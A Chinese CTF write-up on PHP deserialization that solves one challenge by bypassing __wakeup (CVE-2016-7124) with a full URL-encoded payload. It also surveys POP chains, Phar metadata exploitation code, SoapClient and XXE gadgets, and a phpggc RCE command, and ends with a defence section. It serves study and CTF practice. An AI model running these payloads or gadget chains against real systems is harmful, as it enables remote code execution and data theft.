# PHP 反序列化（对象注入）CTF 解题笔记

> 以工作区题目 `class.php` / `index.php` / `flag.php` 为起点，系统梳理 PHP 反序列化漏洞的识别、审计、利用与常见知识点。
> 适用于 CTF / 靶场 / 真实代码审计。

---

## 目录

1. [漏洞本质](#1-漏洞本质)
2. [题目入口与魔法方法](#2-题目入口与魔法方法)
3. [本题全流程精讲](#3-本题全流程精讲)
4. [POP 链（面向属性编程）](#4-pop-链面向属性编程)
5. [经典利用手法](#5-经典利用手法)
6. [魔法方法速查表](#6-魔法方法速查表)
7. [常用 SPL / 原生类（Gadget）](#7-常用-spl--原生类gadget)
8. [PHP 版本差异](#8-php-版本差异)
9. [找反序列化点的审计方法](#9-找反序列化点的审计方法)
10. [payload 生成脚本](#10-payload-生成脚本)
11. [防御与修复](#11-防御与修复)
12. [做题流程速查卡](#12-做题流程速查卡)

---

## 1. 漏洞本质

**序列化（Serialize）**：把对象/数组/字符串转换成可存储、可传输的字符串（与语言无关的表示）。

```php
class A { public $x = 1; }
$a = new A();
echo serialize($a); // O:1:"A":1:{s:1:"x";i:1;}
```

**反序列化（Unserialize）**：把字符串还原成对象/数组/字符串。

```php
$b = unserialize('O:1:"A":1:{s:1:"x";i:1;}');
```

**漏洞根因**：`unserialize()` 接收的是**用户完全可控的字符串**，而 `unserialize` 会**自动实例化对象并自动触发对象的魔法方法**。如果能控制对象的属性，就能操纵这些魔法方法去执行危险操作（读文件、执行代码、SSRF 等）。

> 一句话：**反序列化本身不是漏洞，漏洞是"反序列化 + 危险魔法方法 + 可控属性"组合出来的。**

序列化字符串格式速记：

| 类型 | 格式 | 示例 |
|---|---|---|
| 字符串 | `s:长度:"内容"` | `s:5:"admin"` |
| 整数 | `i:值` | `i:100` |
| 布尔 | `b:0/1` | `b:1` |
| NULL | `N` | `N` |
| 数组 | `a:个数:{key value ...}` | `a:1:{i:0;s:1:"a";}` |
| 对象 | `O:类名长度:"类名":属性个数:{...}` | `O:4:"Name":2:{...}` |

---

## 2. 题目入口与魔法方法

**入口三要素**（读题先找这三个）：

1. 哪里有 `unserialize()`？
2. 输入可控吗？（`$_GET` / `$_POST` / cookie / 数据库 / 文件）
3. 有没有过滤？

本题目入口（`index.php`）：

```php
$select = $_GET['select'];
$res = unserialize(@$select);
```

`select` 完全可控，**无过滤** → 对象注入成型。

**魔法方法（Magical Methods）**：PHP 在特定事件自动调用的函数，是反序列化最大的元凶。核心记忆口诀：

```
构造销毁 反序列化
wakeup->unserialize 时
destruct->对象销毁时
toString->当字符串用时
invoke->当函数用时
```

---

## 3. 本题全流程精讲

`class.php`：

```php
class Name{
    private $username = 'nonono';
    private $password = 'yesyes';

    public function __construct($username,$password){
        $this->username = $username;
        $this->password = $password;
    }

    function __wakeup(){               // unserialize() 时触发
        $this->username = 'guest';
    }

    function __destruct(){             // 对象销毁时触发
        if ($this->password != 100) { ...die(); }
        if ($this->username === 'admin') {
            global $flag;
            echo $flag;                // 危险 sink
        } else { ...die(); }
    }
}
```

### 3.1 目标是什幺

让 `__destruct` 走到 `echo $flag`：

- `$this->password != 100` 为 **false**（即 password 宽松等于 100）
- `$this->username === 'admin'` 为 **true**（严格等于字符串 `admin`）

### 3.2 构造基础 payload（不绕过的话）

```php
$o = new Name('admin','100');
echo serialize($o);
// O:4:"Name":2:{s:14:"\0Name\0username";s:5:"admin";s:14:"\0Name\0password";s:3:"100";}
```

> **私有属性（private）的 key 必须带两个空字节**：`\0ClassName\0property`。
> 即 `\0Name\0username`，长度按字节算：1(空) + 4(Name) + 1(空) + 8(username) = **14**。
> 用双引号包字符串时 `\0` 会被解析成空字节，务必注意。

### 3.3 干扰：`__wakeup` 覆盖了我们的值

一 `unserialize`，`__wakeup` 立刻把 `username` 改成 `guest`，导致 `=== 'admin'` 失败。**这是本题真正的难点。**

### 3.4 绕过 `__wakeup`（CVE-2016-7124）

把序列化串里**声明的属性个数改得比实际多 1**：`O:4:"Name":2:{...}` → `O:4:"Name":3:{...}`。

因为实际类只有 2 个属性，而串里声明了 3 个，低版本 PHP 会**跳过调用 `__wakeup()`**（CVE-2016-7124，PHP < 5.6.25 / < 7.0.10，且注意 7.4+ 已修复）。

这样 `username` 保持 `admin`，`password` 保持 `"100"`。

### 3.5 最终 payload

```php
O:4:"Name":3:{s:14:"\0Name\0username";s:5:"admin";s:14:"\0Name\0password";s:3:"100";}
```

URL 编码后（`\0` → `%00`，`"` → `%22`，`:` → `%3A`，`{` → `%7B`，`}` → `%7D`，`;` → `%3B`）：

```
?select=O%3A4%3A%22Name%22%3A3%3A%7Bs%3A14%3A%22%00Name%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A14%3A%22%00Name%00password%22%3Bs%3A3%3A%22100%22%3B%7D
```

> 实测请求：
> `http://目标/index.php?select=O%3A4%3A%22Name%22%3A3%3A%7Bs%3A14%3A%22%00Name%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A14%3A%22%00Name%00password%22%3Bs%3A3%3A%22100%22%3B%7D`

### 3.6 流程验证

1. `unserialize` → 属性个数 3 > 实际 2 → **跳过 `__wakeup`** → `username=admin`，`password="100"`
2. 对象销毁 → `__destruct`
3. `"100" != 100` → false（宽松比较相等）→ 不 die
4. `"admin" === 'admin'` → true → `echo $flag` → `Syc{dog_dog_dog_dog}` ✅

---

## 4. POP 链（面向属性编程）

只控制一个对象往往不够，很多漏洞需要**跨多个对象的属性串联触发**，形成一条"利用链"（POP Chain，类比 ROP）。

**POP 链思路**：
- 从**危险 sink**（`eval` / `include` / `file_put_contents` / `system` / `echo $flag`）反向找"谁能调用它"。
- 看这些方法的调用条件，用可控属性去满足。
- 多个魔法方法之间互相调用、层层传递参数。

**经典应用**：

- `__wakeup`/`__destruct` 里调用 `include` → 构造 LFI/RFI
- `__toString` 里访问文件 → 读源码
- `__call`/`__invoke` 里调用 `call_user_func` / `system` → RCE

**独立类间的联动图示**：

```php
class A {
    function __destruct() {
        $this->b->run();   // A 的 destruct 调 B 的方法
    }
}
class B {
    public $cmd;
    function run() { system($this->cmd); }  // 危险 sink
}
// payload: 构造 A->b 指向 B，B->cmd 为系统命令
```

---

## 5. 经典利用手法

### 5.1 属性个数+1 绕过 `__wakeup`（CVE-2016-7124）

```php
O:4:"Name":2:{...}  →  O:4:"Name":3:{...}
```

条件：`unserialize` 后的真实属性数 < 声明数。仅适合低版本 PHP。

### 5.2 私有/受保护属性的空字节 key

- 私有：`\0ClassName\0property`
- 受保护：`\0*\0property`（`\0` + `*` + `\0` + 属性名）

生成时用 PHP 脚本最稳妥，避免手写长度出错。

### 5.3 宽松比较 `==` 绕过

如本题 `!= 100`：传入字符串 `"100"`（或数字 `100`）都能通过。`==` 存在强制类型转换，而 `===` 严格，做题要区分。

### 5.4 `__toString` 链（最常见）

对象被当作字符串时触发，常用于把类当路径拼进 `include` / `file_get_contents`。

```php
class Read { public $file;
    function __toString(){ return file_get_contents($this->file); }
}
class X { public $obj;
    function __toString(){ echo $this->obj; }  // 先触发这里，对象被字符串化
}
```

### 5.5 Phar 反序列化

`phar://` 协议的**元数据（meta-data）**在文件被 `file_get_contents` / `include` 等访问时**也会被反序列化**，即使源码里没有 `unserialize()` 调用！常用于配合文件上传。

```php
$phar = new Phar('exp.phar');
$phar->startBuffering();
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$o = new Exploit();
$phar->setMetadata($o);   // 元数据放恶意对象，触发 __destruct / __wakeup
$phar->addFromString('x','x');
$phar->stopBuffering();
// 触发：任意文件操作里用 phar://exp.phar
```

### 5.6 Session 反序列化

PHP 反序列化 session 存储时，若 `session.serialize_handler` 设置不当（如 `php_serialize` 与 `php` 混用），可注入恶意对象。常见场景：`session_start()` 之后的 `$_SESSION`。

### 5.7 Cookie / Base64 包装

很多题目把序列化串 **base64 编码**后再放 cookie，需要先 `base64_decode` 再 `unserialize`。先解码再构造。

### 5.8 数组注入 / 键名绕过

用数组替代对象属性绕过某些 `isset` 判断，或利用 `serialize` 里数组的顺序做处理。

---

## 6. 魔法方法速查表

| 方法 | 触发时机 | 常见利用 |
|---|---|---|
| `__construct()` | `new` 实例化 | 生成初始属性 |
| `__destruct()` | 对象销毁（脚本结束） | 最常用 sink 入口 |
| `__wakeup()` | `unserialize()` 时 | 常用来覆盖属性，需绕过 |
| `__sleep()` | `serialize()` 时 | 决定序列化哪些字段 |
| `__toString()` | 对象被当字符串 | LFI / RCE / 读文件 |
| `__invoke()` | 对象被当函数 | `call_user_func` |
| `__call()` | 调用不存在的方法 | RCE / 拦截 |
| `__callStatic()` | 静态调用不存在的方法 | RCE |
| `__get()` | 访问不存在/不可访问属性 | 数据泄露 |
| `__set()` | 写不存在/不可访问属性 | 覆盖属性 |
| `__isset()` / `__unset()` | isset/unset 属性 | 逻辑绕过 |
| `__clone()` | clone 对象 | 复制干扰 |
| `__debugInfo()` | var_dump 对象 | 信息泄露 |

---

## 7. 常用 SPL / 原生类（Gadget）

利用 PHP 内置类的现成方法，无需依赖题目的类，是"无源码题目 / pop 链"神器。

| 内置类 | 用途 | 说明 |
|---|---|---|
| `SoapClient` | SSRF | 反序列化触发 `__call` 发 HTTP 请求，可 CRLF 注入 header |
| `SimpleXMLElement` | XXE | 触发时解析 XML，可外带实体 |
| `SplFileObject` | 读文件 | 读取指定路径 |
| `SplDoublyLinkedList` | 链式调用 | 辅助构造任意方法调用 |
| `Exception` / `Error` | `__toString` | message 内容可控，配合链 |
| `phar` | Phar 反序列化 | 元数据触发 |
| `GdImage` / `FTP` | 特定场景 | 变形 gadget |

> 真实环境常用现成 **Gadget Chain 工具**：如 `phpggc`（自动生成 Laravel/ThinkPHP/Yii/WordPress 等框架的利用链）。

```
phpggc Laravel/RCE1 'system id'
```

---

## 8. PHP 版本差异

| 版本 | 关键点 |
|---|---|
| PHP 5.x | `__wakeup` 绕过（CVE-2016-7124）有效；宽松类型转换宽松 |
| PHP 7.0–7.3 | `__wakeup` 绕过部分仍有效（视小版本） |
| PHP 7.4+ | `__wakeup` 绕过被修复（属性过多会报错），需换其他思路 |
| PHP 8.x | 魔法方法更严格；`==` 类型转换规则变化；部分 gadget 失效 |

> 做题先确认目标 PHP 版本（`phpinfo()` / 报错信息 / 响应头），不同版本利用方式差别很大。

---

## 9. 找反序列化点的审计方法

1. **全局搜索** `unserialize`、`serialize`、`phar://`、`session_start`。
2. **找魔法方法**：`__destruct`、`__wakeup`、`__toString` 等的定义。
3. **追踪输入流**：`$_GET`/`$_POST`/cookie/文件内容是否流入 `unserialize`。
4. **确认过滤**：有没有正则 / 白名单 / 黑名单。
5. **画出调用链**：手动或借助 `phpgcc` / 静态扫描工具（如 `phpstan`、`rips`、`seay`）生成调用图。
6. **确认版本**：影响绕过方式。

---

## 10. payload 生成脚本

用 PHP 本地生成序列化串，避免手写私有属性空字节和长度的错误。

```php
<?php
class Name {
    private $username = 'admin';
    private $password = '100';
    // 注意：不用写 __construct，直接赋属性即可
}
echo serialize(new Name());
// 亲手改成 O:4:"Name":3:{...} 即可绕过 wakeup
// 或者直接写死：
// echo 'O:4:"Name":3:{s:14:"'."\0Name\0username".'";s:5:"admin";s:14:"'."\0Name\0password".'";s:3:"100";}';
?>
```

在线/命令行生成并编码：

```bash
# 生成 payload
php -r 'class Name{private $u="admin";private $p="100";} echo serialize(new Name);'
# URL 编码
python3 -c "import urllib.parse;print(urllib.parse.quote('O:4:\"Name\":3:{...}'))"
```

---

## 11. 防御与修复

- **不要反序列化不可信数据**：对 `unserialize` 的输入做严格校验。
- `unserialize($data, ['allowed_classes' => false])`：禁止实例化任何类（PHP 7+）。
- 用 `json` 替代 `serialize` 存储用户数据。
- 用白名单校验 `allowed_classes`，只允许安全类。
- 过滤危险输入、开启 `error_reporting`、升级 PHP 到最新版本。
- 对框架 gadget 打补丁、禁用危险函数（`disable_functions`）。

---

## 12. 做题流程速查卡

```
[1] 定位 unserialize 入口
    ↓
[2] 看输入是否可控 & 有无过滤
    ↓
[3] 找魔法方法 & 危险 sink（echo flag / eval / include / system / 文件操作）
    ↓
[4] 明确 sink 触发条件（== 还是 ===）
    ↓
[5] 找干扰逻辑（__wakeup 覆盖等）→ 想绕过
    ↓
[6] 构造序列化 payload（私有属性空字节！属性个数+1 绕 wakeup）
    ↓
[7] 编码（URL / base64）注入
    ↓
[8] 验证 flag / 命令执行结果
```

**核心口诀**：
- 私有属性 key 带 `\0ClassName\0property`
- `__wakeup` 可被属性个数 +1 绕过（低版本）
- 宽松比较用 `"100"` 过 `!= 100`
- 从 sink 反向推 POP 链
- 无源码用内置类 gadget / `phpggc`

---

> 附：本笔记基于工作区题目
> - `E:\DSH1\index.php`（入口：`$_GET['select']` → `unserialize`）
> - `E:\DSH1\class.php`（`Name` 类，`__wakeup` + `__destruct`）
> - `E:\DSH1\flag.php`（`$flag`）
